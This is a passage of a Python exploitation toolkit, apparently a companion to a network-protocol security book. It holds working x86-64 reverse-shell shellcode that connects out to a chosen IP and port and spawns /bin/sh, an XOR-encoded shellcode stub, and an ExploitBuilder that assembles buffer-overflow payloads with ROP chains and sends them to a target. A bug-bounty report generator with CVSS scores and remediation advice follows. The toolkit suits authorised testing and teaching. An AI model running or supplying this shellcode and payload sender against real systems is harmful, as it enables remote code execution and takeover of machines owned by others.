            b"\x5e"                          # pop rsi       (= addr of encoded sc)
            b"\x48\x31\xc9"                 # xor rcx, rcx
            b"\x48\xc7\xc1"                 # mov rcx, ...
            + struct.pack("<I", n)           #   <length>
            + b"\x80\x34\x0e"              # xor byte [rsi+rcx], ...
            + bytes([key])                  #   <key>
            + b"\x48\xff\xc9"              # dec rcx
            + b"\x75\xf4"                  # jnz decode_loop
            + b"\xff\xe6"                  # jmp rsi
            # call_label:
            + b"\xe8\xeb\xff\xff\xff"      # call decode_loop (pushes next addr)
        )
        return stub + encoded, encoded

    @staticmethod
    def bad_byte_check(shellcode: bytes, bad_bytes: List[int]) -> List[int]:
        """
        Return the list of bad bytes found in shellcode.
        If the result is empty, the shellcode is clean for your target.
        """
        bad_set = set(bad_bytes)
        found = sorted(set(b for b in shellcode if b in bad_set))
        if found:
            logging.warning(
                f"[Shellcode] Bad bytes present: {[hex(b) for b in found]}"
            )
        return found

    @staticmethod
    def nop_sled(shellcode: bytes, size: int = 64) -> bytes:
        """Prepend an NOP sled to improve reliability under minor ASLR jitter."""
        return b"\x90" * size + shellcode

    @staticmethod
    def prepare_reverse_shell(ip: str, port: int) -> bytes:
        """
        Assemble a minimal x86-64 Linux reverse shell for the given IP:port.
        Flow: socket() → connect() → dup2(fd,0/1/2) → execve("/bin/sh")
        AUTHORIZED USE ONLY — only deploy on systems you own or have written
        permission to test.
        """
        ip_b   = socket.inet_aton(ip)
        port_b = struct.pack(">H", port)

        sc = (
            # socket(AF_INET=2, SOCK_STREAM=1, 0)
            b"\x6a\x29\x58"                  # push 41; pop rax  (socket syscall)
            b"\x6a\x02\x5f"                  # push 2; pop rdi   (AF_INET)
            b"\x6a\x01\x5e"                  # push 1; pop rsi   (SOCK_STREAM)
            b"\x48\x31\xd2"                  # xor rdx, rdx
            b"\x0f\x05"                      # syscall → rax=fd
            b"\x48\x89\xc7"                  # mov rdi, rax
            # build sockaddr_in on stack: {AF_INET, port, ip, 0}
            b"\x48\x31\xf6\x56"             # xor rsi,rsi; push rsi (8B padding)
            b"\x48\xb9\x02\x00"
            + port_b + ip_b
            + b"\x51"                        # push rcx  (sockaddr_in)
            b"\x48\x89\xe6"                  # mov rsi, rsp
            b"\x6a\x10\x5a"                  # push 16; pop rdx
            b"\x6a\x2a\x58"                  # push 42; pop rax  (connect syscall)
            b"\x0f\x05"                      # syscall
            # dup2(fd, 2); dup2(fd, 1); dup2(fd, 0)
            b"\x6a\x03\x5e"                  # push 3; pop rsi
            b"\x48\xff\xce"                  # dec rsi
            b"\x6a\x21\x58"                  # push 33; pop rax  (dup2 syscall)
            b"\x0f\x05"                      # syscall
            b"\x75\xf8"                      # jnz (loop rsi 2→0)
            # execve("/bin/sh", NULL, NULL)
            + ShellcodeHelper.EXECVE_SH_X64
        )
        return sc


# ── Exploit Builder ────────────────────────────────────────────────────────────

class ExploitBuilder:
    """
    Structured exploit payload assembler. (Ch10: Exploiting Common Vulnerabilities)

    Assembles a complete payload:
      [protocol_prefix] + [A*offset] + [ret_addr] + [rop_chain] + [nop_sled] + [shellcode] + [suffix]

    Supports bad-byte warnings, hexdump preview, and direct send.
    AUTHORIZED USE ONLY.
    """

    def __init__(self, offset: int = 0):
        self._offset     = offset
        self._ret_addr: Optional[int] = None
        self._rop: List[int] = []
        self._shellcode: Optional[bytes] = None
        self._pad_byte   = 0x41           # 'A'
        self._bad_bytes: List[int] = [0x00]
        self._nop_sled   = 0
        self._prefix: bytes = b""
        self._suffix: bytes = b""
        self._notes: List[str] = []

    def set_offset(self, n: int) -> "ExploitBuilder":
        self._offset = n
        return self

    def set_ret(self, addr: int) -> "ExploitBuilder":
        """Set the return address / instruction pointer overwrite value."""
        self._ret_addr = addr
        return self

    def add_rop(self, *addrs: int) -> "ExploitBuilder":
        """Append one or more gadget addresses to the ROP chain."""
        self._rop.extend(addrs)
        return self

    def set_shellcode(self, sc: bytes) -> "ExploitBuilder":
        self._shellcode = sc
        return self

    def set_pad_byte(self, byte: int) -> "ExploitBuilder":
        self._pad_byte = byte & 0xFF
        return self

    def set_bad_bytes(self, bad: List[int]) -> "ExploitBuilder":
        self._bad_bytes = bad
        return self

    def set_nop_sled(self, size: int) -> "ExploitBuilder":
        self._nop_sled = size
        return self

    def set_prefix(self, data: bytes) -> "ExploitBuilder":
        """Protocol header / auth sequence that precedes the overflow."""
        self._prefix = data
        return self

    def set_suffix(self, data: bytes) -> "ExploitBuilder":
        """Protocol trailer or extra bytes appended after the payload."""
        self._suffix = data
        return self

    def note(self, msg: str) -> "ExploitBuilder":
        self._notes.append(msg)
        return self

    def build(self) -> bytes:
        """Assemble and return the complete exploit payload."""
        body = bytes([self._pad_byte]) * self._offset
        if self._ret_addr is not None:
            body += struct.pack("<Q", self._ret_addr)
        for addr in self._rop:
            body += struct.pack("<Q", addr)
        if self._shellcode:
            sc = b"\x90" * self._nop_sled + self._shellcode
            body += sc
        payload = self._prefix + body + self._suffix
        bad_found = [b for b in payload if b in self._bad_bytes]
        if bad_found:
            logging.warning(
                f"[ExploitBuilder] Bad bytes in payload: "
                f"{sorted(set(hex(b) for b in bad_found))}"
            )
        return payload

    def send(self, host: str, port: int, timeout: float = 5.0) -> Optional[bytes]:
        """Send the assembled payload and return the response (None = probable crash)."""
        payload = self.build()
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            s.connect((host, port))
            s.sendall(payload)
            time.sleep(0.3)
            chunks = []
            s.settimeout(2.0)
            try:
                while True:
                    c = s.recv(4096)
                    if not c:
                        break
                    chunks.append(c)
            except socket.timeout:
                pass
            s.close()
            return b"".join(chunks)
        except (socket.error, BrokenPipeError) as e:
            logging.warning(f"[ExploitBuilder] send error (likely crash): {e}")
            return None

    def hexdump(self, width: int = 16) -> str:
        data = self.build()
        lines = [f"Payload ({len(data)} bytes):"]
        for i in range(0, len(data), width):
            chunk = data[i:i + width]
            hex_part = " ".join(f"{b:02x}" for b in chunk).ljust(width * 3)
            asc_part = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
            lines.append(f"  {i:08x}  {hex_part} |{asc_part}|")
        if self._notes:
            lines.append("")
            for note in self._notes:
                lines.append(f"  # {note}")
        return "\n".join(lines)

    def __len__(self) -> int:
        return len(self.build())

    def __repr__(self) -> str:
        return (
            f"ExploitBuilder(offset={self._offset}, "
            f"ret=0x{self._ret_addr:016x}, "
            f"rop_gadgets={len(self._rop)}, "
            f"shellcode={len(self._shellcode or b'')}B)"
        )


# ─────────────────────────────────────────────────────────────────────────────
# 4. BUG BOUNTY REPORT GENERATOR
# ─────────────────────────────────────────────────────────────────────────────

# CVSS v3.1 base metric presets per vulnerability class
_CVSS_PRESETS: Dict[str, Dict[str, str]] = {
    "MEMORY_CORRUPTION": {"AV":"N","AC":"L","PR":"N","UI":"N","S":"C","C":"H","I":"H","A":"H"},
    "DENIAL_OF_SERVICE": {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"N","I":"N","A":"H"},
    "INFO_DISCLOSURE":   {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"H","I":"N","A":"N"},
    "AUTH_BYPASS":       {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"H","I":"H","A":"H"},
    "AUTHZ_BYPASS":      {"AV":"N","AC":"L","PR":"L","UI":"N","S":"U","C":"H","I":"H","A":"N"},
    "COMMAND_INJECTION": {"AV":"N","AC":"L","PR":"N","UI":"N","S":"C","C":"H","I":"H","A":"H"},
    "SQL_INJECTION":     {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"H","I":"H","A":"N"},
    "PATH_TRAVERSAL":    {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"H","I":"L","A":"N"},
    "FORMAT_STRING":     {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"H","I":"H","A":"H"},
    "INTEGER_OVERFLOW":  {"AV":"N","AC":"H","PR":"N","UI":"N","S":"U","C":"L","I":"L","A":"H"},
    "MEMORY_EXHAUSTION": {"AV":"N","AC":"L","PR":"N","UI":"N","S":"U","C":"N","I":"N","A":"H"},
}

_CWE_MAP: Dict[str, Tuple[str, str]] = {
    "MEMORY_CORRUPTION": ("CWE-787",  "Out-of-bounds Write"),
    "DENIAL_OF_SERVICE": ("CWE-400",  "Uncontrolled Resource Consumption"),
    "INFO_DISCLOSURE":   ("CWE-200",  "Exposure of Sensitive Information"),
    "AUTH_BYPASS":       ("CWE-287",  "Improper Authentication"),
    "AUTHZ_BYPASS":      ("CWE-285",  "Improper Authorization"),
    "COMMAND_INJECTION": ("CWE-78",   "Improper Neutralization of OS Command Elements"),
    "SQL_INJECTION":     ("CWE-89",   "Improper Neutralization of SQL Special Elements"),
    "PATH_TRAVERSAL":    ("CWE-22",   "Improper Limitation of a Pathname to a Restricted Directory"),
    "FORMAT_STRING":     ("CWE-134",  "Use of Externally-Controlled Format String"),
    "INTEGER_OVERFLOW":  ("CWE-190",  "Integer Overflow or Wraparound"),
    "MEMORY_EXHAUSTION": ("CWE-789",  "Memory Allocation with Excessive Size Value"),
}

_REMEDIATION: Dict[str, str] = {
    "MEMORY_CORRUPTION": (
        "Use memory-safe languages or enable compiler mitigations (ASan, stack canaries, "
        "RELRO, NX, PIE). Audit all buffer operations; validate input lengths before "
        "copying into fixed-size buffers. Replace unsafe APIs (strcpy, sprintf) with "
        "bounded equivalents."
    ),
    "DENIAL_OF_SERVICE": (
        "Implement per-connection and global rate limiting. Set hard timeouts on all "
        "blocking operations. Validate and cap all size fields before allocating memory "
        "or entering loops. Use backpressure mechanisms."
    ),
    "INFO_DISCLOSURE": (
        "Remove verbose error messages, stack traces, internal paths, and version strings "
        "from production responses. Apply least-privilege to process and file permissions. "
        "Audit all error-handling paths."
    ),
    "AUTH_BYPASS": (
        "Apply authentication checks on every code path — not just at the entry point. "
        "Use constant-time comparison for credentials. Enforce session expiry. "
        "Implement multi-factor authentication for sensitive operations."
    ),
    "AUTHZ_BYPASS": (
        "Enforce authorization server-side on every request. Apply the principle of "
        "least privilege. Use a centralized authorization middleware that cannot be "
        "bypassed by client-supplied parameters."
    ),
    "COMMAND_INJECTION": (
        "Never pass user-supplied data to a shell. Use parameterized API calls "
        "(execve with argv arrays, not system/popen). Allowlist valid input characters. "
        "Run the service with the minimum OS privileges required."
    ),
    "SQL_INJECTION": (
        "Use parameterized queries or prepared statements exclusively. Never concatenate "
        "user input into SQL strings. Apply least-privilege database accounts that cannot "
        "DROP or access unrelated tables."
    ),
    "PATH_TRAVERSAL": (
        "Canonicalize all file paths before use (realpath()). Verify the resolved path "
        "starts with the expected base directory before opening the file. Use chroot "
        "jails or container filesystem namespaces to limit access."
    ),
    "FORMAT_STRING": (
        "Never pass user-controlled data as the format-string argument to printf-family "
        "functions. Always use a fixed literal format string: printf(\"%s\", user_input). "
        "Enable -Wformat-security compiler warnings."
    ),
    "INTEGER_OVERFLOW": (
        "Use size_t / unsigned types for sizes and lengths. Check for overflow "
        "before arithmetic (use __builtin_add_overflow or safe-integer libraries). "
        "Validate that length fields match actual data sizes before allocation."
    ),
    "MEMORY_EXHAUSTION": (
        "Enforce per-request and global memory limits. Cap all size fields before "
        "allocating. Reject oversized requests with a 413/400 error early in the "
        "pipeline before any significant work is done."
    ),
}


def _cvss31_score(m: Dict[str, str]) -> Tuple[float, str]:
    """
    Compute CVSS v3.1 Base Score from metric abbreviation dict.
    Returns (score, severity_label).
    """
    AV  = {"N": 0.85, "A": 0.62, "L": 0.55, "P": 0.20}
    AC  = {"L": 0.77, "H": 0.44}
    PR  = {"N": 0.85, "L": 0.62, "H": 0.27}
    PRS = {"N": 0.85, "L": 0.50, "H": 0.50}  # PR when scope=Changed
    UI  = {"N": 0.85, "R": 0.62}
    CIA = {"N": 0.00, "L": 0.22, "H": 0.56}

    sc = m.get("S", "U") == "C"
    av = AV.get(m.get("AV", "N"), 0.85)
    ac = AC.get(m.get("AC", "L"), 0.77)
    pr = (PRS if sc else PR).get(m.get("PR", "N"), 0.85)
    ui = UI.get(m.get("UI", "N"), 0.85)
    c  = CIA.get(m.get("C",  "N"), 0.0)
    i  = CIA.get(m.get("I",  "N"), 0.0)
    a  = CIA.get(m.get("A",  "N"), 0.0)

    iss = 1.0 - (1.0 - c) * (1.0 - i) * (1.0 - a)
    impact = (7.52 * (iss - 0.029) - 3.25 * (iss - 0.02) ** 15) if sc else (6.42 * iss)
    exploitability = 8.22 * av * ac * pr * ui

    if impact <= 0:
        base = 0.0
    elif sc:
        base = min(1.08 * (impact + exploitability), 10.0)
    else:
        base = min(impact + exploitability, 10.0)

    base = math.ceil(base * 10) / 10  # round up to 1 decimal place

    sev = (
        "None"     if base == 0.0 else
        "Low"      if base < 4.0  else
        "Medium"   if base < 7.0  else
        "High"     if base < 9.0  else
        "Critical"
    )
    return base, sev


class BugBountyReport:
    """
    Generate structured security reports from FuzzSession findings.

    Output formats:
      - Markdown  — suitable for HackerOne, Bugcrowd, GitHub Security Advisories
      - JSON      — machine-readable for programmatic processing
      - Summary   — concise terminal printout with severity bar chart

    Each finding gets:
      - CVSS v3.1 base score and vector string
      - CWE ID and name
      - Proof-of-concept payload (hex + ASCII + reproduction snippet)
      - Remediation guidance mapped to the specific vulnerability class

    AUTHORIZED USE ONLY.
    """

    def __init__(
        self,
        session: "FuzzSession",
        program_name: str = "Target Application",
        target_url: str = "",
        tester: str = "Security Researcher",
        report_date: Optional[str] = None,
    ):
        self.session = session
        self.program = program_name
        self.target_url = target_url
        self.tester = tester
        self.date = report_date or time.strftime("%Y-%m-%d")
        self._processed = self._process()

    def _process(self) -> List[Dict]:
        if not _BASE_AVAILABLE:
            return []
        results = []
        for idx, f in enumerate(self.session.findings, 1):
            key = f.vuln_class.name
            m   = _CVSS_PRESETS.get(key, _CVSS_PRESETS["INFO_DISCLOSURE"])
            score, sev = _cvss31_score(m)
            cwe_id, cwe_name = _CWE_MAP.get(key, ("CWE-0", "Unknown"))
            results.append({
                "idx":       idx,
                "finding":   f,
                "score":     score,
                "severity":  sev,
                "metrics":   m,
                "cwe_id":    cwe_id,
                "cwe_name":  cwe_name,
                "remediation": _REMEDIATION.get(key, "Review and patch the affected component."),
            })
        results.sort(key=lambda d: d["score"], reverse=True)
        return results

    def _sev_counts(self) -> Dict[str, int]:
        counts: Dict[str, int] = {s: 0 for s in ("Critical", "High", "Medium", "Low", "None")}
        for d in self._processed:
            counts[d["severity"]] += 1
        return counts

    def generate_markdown(self) -> str:
        sc = self._sev_counts()
        target = self.target_url or f"{self.session.target}:{self.session.port}"
        duration = time.time() - self.session.start_time

        lines = [
            f"# Security Assessment Report — {self.program}",
            "",
            f"| Field | Value |",
            f"|-------|-------|",
            f"| **Date** | {self.date} |",
            f"| **Target** | `{target}` |",
            f"| **Protocol** | {self.session.protocol} |",
            f"| **Tester** | {self.tester} |",
            f"| **Test Duration** | {duration:.0f}s |",
            f"| **Total Test Cases** | {self.session.total_cases} |",
            f"| **Crashes Observed** | {self.session.crashes} |",
            "",
            "---",
            "",
            "## Executive Summary",
            "",
            f"Automated protocol-level security assessment of **{self.program}** "
            f"identified **{len(self.session.findings)} vulnerability(s)**:",
            "",
            "| Severity | Count |",
            "|:---------|------:|",
        ]
        for sev in ("Critical", "High", "Medium", "Low"):
            n = sc.get(sev, 0)
            lines.append(f"| {sev} | {n} |")

        lines += ["", "---", "", "## Findings", ""]

        for d in self._processed:
            f = d["finding"]
            mv = d["metrics"]
            vector = (
                f"CVSS:3.1/AV:{mv['AV']}/AC:{mv['AC']}/PR:{mv['PR']}/UI:{mv['UI']}"
                f"/S:{mv['S']}/C:{mv['C']}/I:{mv['I']}/A:{mv['A']}"
            )
            payload_hex = f.payload.hex()
            if len(payload_hex) > 256:
                payload_hex = payload_hex[:256] + f"... (+{(len(f.payload)-128)} bytes)"
            poc_ascii = "".join(
                chr(b) if 32 <= b < 127 else "." for b in f.payload[:80]
            )
            resp_preview = ""
            if f.response:
                resp_preview = "".join(
                    chr(b) if 32 <= b < 127 else "." for b in f.response[:200]
                )

            lines += [
                f"### [{d['severity']} — {d['score']}] "
                f"{f.vuln_class.name.replace('_', ' ').title()}",
                "",
                f"| Attribute | Value |",
                f"|-----------|-------|",
                f"| **Severity** | {d['severity']} ({d['score']}) |",
                f"| **CVSS v3.1 Vector** | `{vector}` |",
                f"| **CWE** | [{d['cwe_id']}](https://cwe.mitre.org/data/definitions/"
                f"{d['cwe_id'][4:]}.html): {d['cwe_name']} |",
                f"| **Target** | `{f.target}:{f.port}` |",
                f"| **Reproducible** | {'Yes ✓' if f.reproducible else 'Unconfirmed'} |",
                f"| **Timestamp** | {f.timestamp} |",
                "",
                "**Description**",
                "",
                f.description,
                "",
                "**Proof of Concept**",
                "",
                "```",
                f"Payload (hex):   {payload_hex}",
                f"Payload (ASCII): {poc_ascii}",
                "```",
                "",
                "```python",
                "from netproto_exploit_toolkit import NetClient",
                f"client = NetClient({f.target!r}, {f.port})",
                "client.connect()",
                f"client.send(bytes.fromhex({f.payload[:64].hex()!r}))",
                "response = client.receive()",
                "```",
                "",
            ]
            if resp_preview:
                lines += [
                    "**Response Observed**",
                    "",
                    "```",
                    resp_preview,
                    "```",
                    "",
                ]
            else:
                lines += [
                    "**Response**: *(none — probable crash)*",
                    "",
                ]

            lines += [
                "**Remediation**",
                "",
                d["remediation"],
                "",
                "---",
                "",
            ]

        lines += [
            "## Methodology",
            "",
            "| Technique | Description |",
            "|-----------|-------------|",
            "| Field-aware mutation | Each protocol field mutated independently; "
            "others held valid to bypass structural checks |",
            "| Coverage-guided fuzzing | Response size/latency/error fingerprints "
            "used to detect novel server code paths |",
            "| Injection probing | Protocol-aware SQL, command, format-string, "
            "and path-traversal payloads |",
            "| MITM interception | Active traffic modification to analyse "
            "protocol behaviour under altered inputs |",
            "",
            "*All testing was conducted with explicit written authorization. "
            "No production data was accessed or exfiltrated.*",
            "",
            "---",
            "",
            f"*Generated by netproto_advanced.py — {self.date}*",
        ]
        return "\n".join(lines)

    def generate_json(self) -> str:
        data = {
            "report_date": self.date,
            "program": self.program,
            "target": self.target_url or f"{self.session.target}:{self.session.port}",
            "protocol": self.session.protocol,
            "tester": self.tester,
            "summary": {
                "total_cases": self.session.total_cases,
                "crashes": self.session.crashes,
                "total_findings": len(self.session.findings),
                "severity_distribution": self._sev_counts(),
            },
            "findings": [],
        }
        for d in self._processed:
            f = d["finding"]
            mv = d["metrics"]
            data["findings"].append({
                "id":          d["idx"],
                "vuln_class":  f.vuln_class.name,
                "severity":    d["severity"],
                "cvss_score":  d["score"],
                "cvss_vector": (
                    f"CVSS:3.1/AV:{mv['AV']}/AC:{mv['AC']}/PR:{mv['PR']}/UI:{mv['UI']}"
                    f"/S:{mv['S']}/C:{mv['C']}/I:{mv['I']}/A:{mv['A']}"
                ),
                "cvss_metrics": mv,
                "cwe":         {"id": d["cwe_id"], "name": d["cwe_name"]},
                "description": f.description,
                "target":      f"{f.target}:{f.port}",
                "payload_hex": f.payload.hex(),
                "reproducible": f.reproducible,
                "timestamp":   f.timestamp,
                "remediation": d["remediation"],
            })
        return json.dumps(data, indent=2)

    def save(self, path: str, fmt: str = "markdown") -> None:
        """Save report. fmt: 'markdown' | 'json'"""
        p = Path(path)
        content = self.generate_json() if fmt == "json" else self.generate_markdown()
        p.write_text(content, encoding="utf-8")
        logging.info(f"[Report] {fmt} report saved → {p}")

    def print_summary(self) -> None:
        sc = self._sev_counts()
        SEV_BARS = {"Critical": "█", "High": "▓", "Medium": "▒", "Low": "░"}
        print(f"\n{'═'*62}")
        print(f"  {self.program}")
        print(f"  {self.target_url or f'{self.session.target}:{self.session.port}'}"
              f"  [{self.session.protocol}]  {self.date}")
        print(f"{'─'*62}")
        print(f"  Cases: {self.session.total_cases:>6}   "
              f"Crashes: {self.session.crashes:>4}   "
              f"Findings: {len(self.session.findings):>3}")
        print(f"{'─'*62}")
        for sev in ("Critical", "High", "Medium", "Low"):
            n = sc.get(sev, 0)
            if n:
                bar = SEV_BARS.get(sev, "·") * n
                print(f"  {sev:10s}  {bar} ({n})")
        print(f"{'─'*62}")
        for d in self._processed:
            f = d["finding"]
            cwe = d["cwe_id"]
            desc = f.description[:48] + "..." if len(f.description) > 48 else f.description
            print(
                f"  [{d['severity'][:4]:4s} {d['score']:4.1f}]"
                f"  {cwe}  {f.vuln_class.name[:20]:<20}  {desc}"
            )
        print(f"{'═'*62}\n")


# ─────────────────────────────────────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────────────────────────────────────

def main() -> int:
    import argparse
    import sys

    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s %(levelname)-8s %(message)s",
        datefmt="%H:%M:%S",
    )

    p = argparse.ArgumentParser(
        description="Advanced Security Research Toolkit (Forshaw Ch10 extensions)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
EXAMPLES:

  # Coverage-guided fuzz from a seed directory (seeds from PortForwardProxy)
  %(prog)s covfuzz -t 192.168.1.100 -p 9000 --seed-dir /tmp/proto_seeds --iters 5000

  # Entropy analysis of a seed directory → show field structure
  %(prog)s entropy --seed-dir /tmp/proto_seeds

  # Detect field boundaries and print a skeleton Packet definition
  %(prog)s recon --seed-dir /tmp/proto_seeds --name MyProto

  # Scan a binary for ROP gadgets
  %(prog)s rop --binary /path/to/target --base 0x400000

  # Generate a De Bruijn cyclic pattern
  %(prog)s cyclic --length 2048

  # Find offset of a value in a previously generated pattern
  %(prog)s cyclic --find 0x6161616261616163

  # Generate a bug bounty report from a saved FuzzSession JSON
  %(prog)s report --session /tmp/session.json --program "Target App" --output report.md
        """,
    )

    sub = p.add_subparsers(dest="cmd", required=True)

    # covfuzz
    sp = sub.add_parser("covfuzz", help="Coverage-guided fuzzer")
    sp.add_argument("-t", "--target",   required=True)
    sp.add_argument("-p", "--port",     type=int, required=True)
    sp.add_argument("--seed-dir",       required=True,
                    help="Directory of seed .bin files (from PortForwardProxy)")
    sp.add_argument("--iters",          type=int, default=2000)
    sp.add_argument("--corpus-size",    type=int, default=500)

    # entropy
    sp = sub.add_parser("entropy", help="Per-position entropy analysis")
    sp.add_argument("--seed-dir", required=True)

    # recon
    sp = sub.add_parser("recon", help="Field boundary detection + Packet skeleton")
    sp.add_argument("--seed-dir", required=True)
    sp.add_argument("--name",     default="UnknownProto")
    sp.add_argument("--diff",     action="store_true",
                    help="Also show capture diff classification")

    # rop
    sp = sub.add_parser("rop", help="ROP gadget scanner")
    sp.add_argument("--binary",  required=True, help="Path to binary")
    sp.add_argument("--base",    default="0x0", help="Base address (hex)")
    sp.add_argument("--find",    default=None,  help="Filter gadgets by mnemonic substring")
    sp.add_argument("--limit",   type=int, default=50)

    # cyclic
    sp = sub.add_parser("cyclic", help="Cyclic pattern generator / offset finder")
    sp.add_argument("--length",  type=int, default=1024)
    sp.add_argument("--find",    default=None,
                    help="Find offset of hex value (e.g. 0x41424344)")
    sp.add_argument("--output",  default=None, help="Save pattern to file")

    # report
    sp = sub.add_parser("report", help="Generate bug bounty report")
    sp.add_argument("--session", required=True, help="FuzzSession JSON path")
    sp.add_argument("--program", default="Target Application")
    sp.add_argument("--url",     default="")
    sp.add_argument("--tester",  default="Security Researcher")
    sp.add_argument("--output",  default="report.md")
    sp.add_argument("--format",  default="markdown", choices=["markdown", "json"])

    args = p.parse_args()

    if args.cmd == "covfuzz":
        if not _BASE_AVAILABLE:
            sys.exit("netproto_exploit_toolkit required for covfuzz")
        seed_dir = Path(args.seed_dir)
        seeds = [f.read_bytes() for f in sorted(seed_dir.glob("*.bin"))]
        if not seeds:
            sys.exit(f"No .bin seed files found in {seed_dir}")
        print(f"[*] Loaded {len(seeds)} seeds from {seed_dir}")
        client = NetClient(args.target, args.port)
        session = FuzzSession(
            target=args.target, port=args.port, protocol="unknown"
        )
        fuzzer = CoverageGuidedFuzzer(client, seeds, args.corpus_size)
        findings = fuzzer.run(session, max_iterations=args.iters)
        print(f"\n[*] {fuzzer.coverage_summary()}")
        print(f"[*] Findings: {len(findings)}   Crashes: {session.crashes}")
        for f in findings:
            print(f"  [{f.severity}] {f.vuln_class.name}: {f.description[:72]}")

    elif args.cmd == "entropy":
        seed_dir = Path(args.seed_dir)
        corpus = [f.read_bytes() for f in sorted(seed_dir.glob("*.bin"))]
        if not corpus:
            sys.exit(f"No .bin files in {seed_dir}")
        ea = EntropyAnalyzer(corpus)
        print(ea.summary())

    elif args.cmd == "recon":
        seed_dir = Path(args.seed_dir)
        corpus = [f.read_bytes() for f in sorted(seed_dir.glob("*.bin"))]
        if not corpus:
            sys.exit(f"No .bin files in {seed_dir}")
        bd = FieldBoundaryDetector(corpus)
        boundaries = bd.detect()
        print(f"[*] Detected {len(boundaries)} field boundaries at positions: {boundaries}")
        print()
        print(bd.suggest_packet(args.name))
        if args.diff:
            print()
            print(CaptureDiff.full_report(corpus))

    elif args.cmd == "rop":
        base = int(args.base, 16)
        scanner = ROPGadgetScanner.from_file(args.binary, base)
        if args.find:
            gadgets = scanner.find(args.find)
            print(f"[*] Gadgets matching '{args.find}': {len(gadgets)}")
        else:
            gadgets = scanner.scan()
            print(f"[*] Total gadgets found: {len(gadgets)}")
        for g in gadgets[:args.limit]:
            print(f"  {g}")

    elif args.cmd == "cyclic":
        if args.find:
            val = int(args.find, 16)
            pattern = CyclicPattern.generate(args.length)
            off = CyclicPattern.find_offset_int(pattern, val)
            if off >= 0:
                print(f"[*] Offset: {off} bytes (0x{off:x})")
            else:
                print(f"[!] Value {args.find} not found in pattern of length {args.length}")
        else:
            pattern = CyclicPattern.generate(args.length)
            if args.output:
                Path(args.output).write_bytes(pattern)
                print(f"[*] Pattern ({args.length}B) saved to {args.output}")
            else:
                sys.stdout.buffer.write(pattern)

    elif args.cmd == "report":
        if not _BASE_AVAILABLE:
            sys.exit("netproto_exploit_toolkit required for report generation")
        session_path = Path(args.session)
        if not session_path.exists():
            sys.exit(f"Session file not found: {session_path}")
        # Load session from JSON export (Reporter.save_json from base toolkit)
        raw = json.loads(session_path.read_text())
        session = FuzzSession(
            target=raw.get("target", "unknown"),
            port=raw.get("port", 0),
            protocol=raw.get("protocol", "unknown"),
        )
        session.total_cases = raw.get("test_cases", 0)
        session.crashes = raw.get("crashes", 0)
        for fd in raw.get("findings", []):
            try:
                # Reporter.save_json uses "class"; BugBountyReport.generate_json uses "vuln_class"
                vc_name = fd.get("vuln_class") or fd.get("class", "INFO_DISCLOSURE")
                vc = VulnClass[vc_name]
            except (KeyError, ValueError):
                vc = VulnClass.INFO_DISCLOSURE
            session.findings.append(Finding(
                timestamp=fd.get("timestamp", ""),
                vuln_class=vc,
                target=fd.get("target", session.target),
                port=fd.get("port", session.port),
                payload=bytes.fromhex(fd.get("payload_hex", "")),
                response=bytes.fromhex(fd.get("response_hex", "")),
                description=fd.get("description", ""),
                severity=fd.get("severity", "MEDIUM"),
                reproducible=fd.get("reproducible", False),
                notes=fd.get("notes", ""),
            ))
        report = BugBountyReport(
            session=session,
            program_name=args.program,
            target_url=args.url,
            tester=args.tester,
        )
        report.print_summary()
        report.save(args.output, fmt=args.format)
        print(f"[*] Report saved → {args.output}")
    return 0


if __name__ == "__main__":
    import sys as _sys
    _sys.exit(main())
